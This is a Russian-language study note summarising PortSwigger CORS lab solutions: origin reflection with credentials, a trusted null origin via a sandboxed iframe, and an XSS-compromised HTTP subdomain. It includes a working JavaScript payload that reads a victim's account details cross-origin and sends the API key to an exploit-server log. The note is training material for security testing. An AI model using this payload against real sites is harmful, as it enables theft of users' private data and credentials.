---
tags: [portswigger, cors]
status: reference
note: reference-разбор (не verified-live) — требует exploit-сервер; сверить на лабе
updated: 2026-10-27
---

# CORS — PortSwigger (все лабы)

> [!info] Связка: [[🧠 Methodology#🔀 CORS|чеклист CORS]].

- **Basic (origin reflection + credentials)** — `/accountDetails` отдаёт `Access-Control-Allow-Origin: <reflected>` + `Allow-Credentials: true`. Exploit-сервер:
  ```js
  var x=new XMLHttpRequest();x.onload=()=>fetch('/log?k='+x.responseText);
  x.open('GET','https://TARGET/accountDetails',true);x.withCredentials=true;x.send();
  ```
  → утянуть API-ключ жертвы → войти.
- **Trusted null origin** — сервер доверяет `Origin: null`: отправить запрос из `<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>...</script>">` (sandboxed iframe даёт `null` origin).
- **Trusted insecure protocols (subdomain)** — ACAO доверяет `*.target` и есть XSS на `http://stock.target` → через него сделать CORS-запрос к `https://target/accountDetails` (http-поддомен → MITM/XSS → креды).

> [!tip] PoC всегда со **своего** origin + `withCredentials=true`; импакт = кросс-origin чтение приватных данных. Проверять `null`, слабый regex поддоменов, http-поддомены.
